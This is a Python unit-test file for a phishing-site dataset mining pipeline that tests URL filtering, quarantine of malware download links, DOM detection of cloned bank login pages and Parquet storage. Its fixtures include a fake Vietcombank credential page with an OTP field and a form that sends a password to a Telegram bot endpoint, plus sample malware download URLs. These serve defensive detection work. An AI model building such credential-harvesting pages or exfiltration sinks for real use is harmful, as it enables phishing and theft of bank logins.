"""
ALETHEOR AI - PLAN 01 VERIFICATION SUITE
Unit and integration tests for Malicious Threat Dataset Mining:
- Feed ingestion, filtering & de-duplication
- Async Prober safety quarantine (.exe, .zip, .apk, binary payloads)
- DOM Forensic Snapshotting (Formless password, OTP, Telegram/Discord sinks, MurmurHash3)
- PDPA 2010 privacy compliance
- Apache Parquet storage schema validation
"""

import os
import sys
import unittest
import tempfile
import json
import pandas as pd
import pyarrow.parquet as pq

# Ensure import paths
CURRENT_DIR = os.path.dirname(os.path.abspath(__file__))
CORE_DIR = os.path.dirname(CURRENT_DIR)
sys.path.insert(0, CORE_DIR)

from dataset_mining.feed_harvester import FeedHarvester, ThreatTarget
from dataset_mining.async_prober import AsyncProber
from dataset_mining.dom_snapshotter import DomSnapshotter
from dataset_mining.parquet_storage import ParquetStorage, PARQUET_SCHEMA


class TestPlan01MaliciousDatasetMining(unittest.TestCase):

    def setUp(self):
        self.snapshotter = DomSnapshotter()
        self.prober = AsyncProber(timeout_seconds=2.0)
        self.harvester = FeedHarvester(max_per_domain=2)

    def test_01_harvester_candidate_filtering_and_domain_cap(self):
        """Validates that candidate URLs are filtered, deduplicated, and domain-capped."""
        # Valid URLs
        self.assertTrue(self.harvester.is_candidate_acceptable("http://phish-login-vcb.xyz/login"))
        self.harvester.register_candidate("http://phish-login-vcb.xyz/login")

        # Duplicate URL rejected
        self.assertFalse(self.harvester.is_candidate_acceptable("http://phish-login-vcb.xyz/login"))

        # Second URL on same root domain accepted (cap is 2)
        self.assertTrue(self.harvester.is_candidate_acceptable("http://auth.phish-login-vcb.xyz/step2"))
        self.harvester.register_candidate("http://auth.phish-login-vcb.xyz/step2")

        # Third URL on same root domain rejected because max_per_domain is 2
        self.assertFalse(self.harvester.is_candidate_acceptable("http://portal.phish-login-vcb.xyz/step3"))

        # Non-HTTP/HTTPS rejected
        self.assertFalse(self.harvester.is_candidate_acceptable("ftp://ftp.malicious.xyz/file"))
        self.assertFalse(self.harvester.is_candidate_acceptable("javascript:alert(1)"))

    def test_02_async_prober_safety_quarantine_binary_extensions(self):
        """Validates that dangerous binary extensions (.exe, .apk, .dll, .iso, .zip) are quarantined."""
        dangerous_urls = [
            "http://malware-drop.com/payload.exe",
            "http://trojan-download.xyz/update.apk",
            "http://bank-stealer.org/setup.zip",
            "http://exploit.net/driver.dll",
            "http://ransomware.site/disk.iso"
        ]
        for url in dangerous_urls:
            self.assertTrue(self.prober._is_dangerous_url(url), f"Failed to quarantine: {url}")

        safe_url = "http://phish-portal.xyz/login.php?user=test"
        self.assertFalse(self.prober._is_dangerous_url(safe_url))

    def test_03_dom_snapshotter_formless_evasion_and_otp(self):
        """Validates detection of formless password and OTP fields (advanced phishing evasion)."""
        html_formless = """
        <!DOCTYPE html>
        <html>
        <head><title>Vietcombank Digibank Login</title></head>
        <body>
            <div class="stealth-container">
                <input type="text" id="username" placeholder="Tên đăng nhập">
                <!-- Formless password input: no <form> parent -->
                <input type="password" id="user_pwd" placeholder="Mật khẩu">
                <input type="text" id="sms_otp" placeholder="Nhập mã OTP SMS">
                <button onclick="sendToBot()">Đăng nhập</button>
            </div>
        </body>
        </html>
        """
        result = self.snapshotter.analyze(html_formless, "http://fake-vcb-portal.top/auth", "vietcombank")

        self.assertEqual(result["title"], "Vietcombank Digibank Login")
        self.assertTrue(result["has_password"])
        self.assertTrue(result["has_otp"])
        self.assertTrue(result["has_formless_password"])
        self.assertTrue(result["cloned_signature_detected"])

    def test_04_dom_snapshotter_external_sink_detection(self):
        """Validates detection of exfiltration sinks (Telegram bots, Discord webhooks)."""
        html_sink = """
        <html>
        <body>
            <form action="https://api.telegram.org/bot987654321:ABCdef/sendMessage" method="POST">
                <input type="password" name="pwd">
                <input type="submit" value="Xác nhận">
            </form>
        </body>
        </html>
        """
        result = self.snapshotter.analyze(html_sink, "http://scam-vietcombank.xyz/portal")
        self.assertTrue(result["has_external_sink"])
        self.assertIn("https://api.telegram.org/bot987654321:ABCdef/sendMessage", result["form_actions"])

    def test_05_dom_snapshotter_null_links_ratio(self):
        """Validates calculation of hollow-shell null links ratio."""
        html_links = """
        <html>
        <body>
            <a href="#">Trang chủ</a>
            <a href="javascript:void(0)">Tin tức</a>
            <a href="">Liên hệ</a>
            <a href="https://example.com/about">Giới thiệu</a>
        </body>
        </html>
        """
        result = self.snapshotter.analyze(html_links, "http://fake-site.com")
        self.assertEqual(result["total_links"], 4)
        # 3 out of 4 are null links -> 0.75
        self.assertEqual(result["null_links_ratio"], 0.75)

    def test_06_dom_snapshotter_pdpa_sanitization(self):
        """Validates that script tags and pre-filled form values are sanitized (PDPA 2010 compliance)."""
        raw_html = """
        <html>
        <head><script>eval('malicious_keylogger');</script></head>
        <body>
            <input type="text" name="user_ssn" value="990101-14-5566">
            <input type="password" name="password" value="SecretP@ssword123">
        </body>
        </html>
        """
        sanitized = self.snapshotter._sanitize_dom(raw_html)
        self.assertNotIn("malicious_keylogger", sanitized)
        self.assertNotIn("990101-14-5566", sanitized)
        self.assertNotIn("SecretP@ssword123", sanitized)
        self.assertIn('value=""', sanitized)

    def test_07_parquet_storage_schema_and_roundtrip(self):
        """Validates writing, appending, reading, and schema conformance of Parquet storage."""
        with tempfile.TemporaryDirectory() as tmpdir:
            fpath = os.path.join(tmpdir, "test_malicious.parquet")
            storage = ParquetStorage(fpath)

            sample_record = {
                "sample_id": "mal_test_001",
                "source_feed": "phishtank",
                "harvested_at": "2026-10-28T14:30:00Z",
                "initial_url": "http://fake-vcb.xyz/auth",
                "final_url": "http://fake-vcb.xyz/auth/step2.php",
                "redirect_hops": 1,
                "http_status": 200,
                "ip_address": "103.28.14.55",
                "asn_number": "AS135905",
                "asn_country": "VN",
                "tls_info": {"has_ssl": False, "issuer": None, "valid_days": None},
                "dom_structural_metadata": {
                    "title": "VCB Login",
                    "has_password": True,
                    "has_otp": True,
                    "null_links_ratio": 0.8
                },
                "raw_dom_summary": "<html><body>Clean DOM</body></html>",
                "ground_truth_label": 1
            }

            count = storage.save([sample_record], append=False)
            self.assertEqual(count, 1)

            # Validate schema
            stats = storage.validate_schema()
            self.assertTrue(stats["valid"])
            self.assertEqual(stats["total_records"], 1)
            self.assertEqual(stats["http_200_ratio"], 1.0)
            self.assertEqual(stats["ground_truth_label_1_ratio"], 1.0)

            # Test Append
            sample_record_2 = dict(sample_record)
            sample_record_2["sample_id"] = "mal_test_002"
            sample_record_2["initial_url"] = "http://fake-maybank.cc/secure"
            count_appended = storage.save([sample_record_2], append=True)
            self.assertEqual(count_appended, 2)

            df = storage.load()
            self.assertEqual(len(df), 2)
            self.assertIn("mal_test_001", df["sample_id"].values)
            self.assertIn("mal_test_002", df["sample_id"].values)

    def test_08_production_dataset_file_verification(self):
        """Verifies the actual generated production dataset in dataset_mining/data/malicious_telemetry.parquet."""
        prod_parquet = os.path.join(CORE_DIR, "dataset_mining", "data", "malicious_telemetry.parquet")
        self.assertTrue(os.path.exists(prod_parquet), "Production Parquet file does not exist!")

        storage = ParquetStorage(prod_parquet)
        stats = storage.validate_schema()
        self.assertTrue(stats["valid"], f"Schema validation error: {stats.get('error')}")
        self.assertGreaterEqual(stats["total_records"], 50, "Expected at least 50 verified live records in initial harvest.")
        self.assertEqual(stats["http_200_ratio"], 1.0, "Expected 100% HTTP 200 live records.")
        self.assertEqual(stats["ground_truth_label_1_ratio"], 1.0, "Expected 100% label = 1.")


if __name__ == "__main__":
    unittest.main()
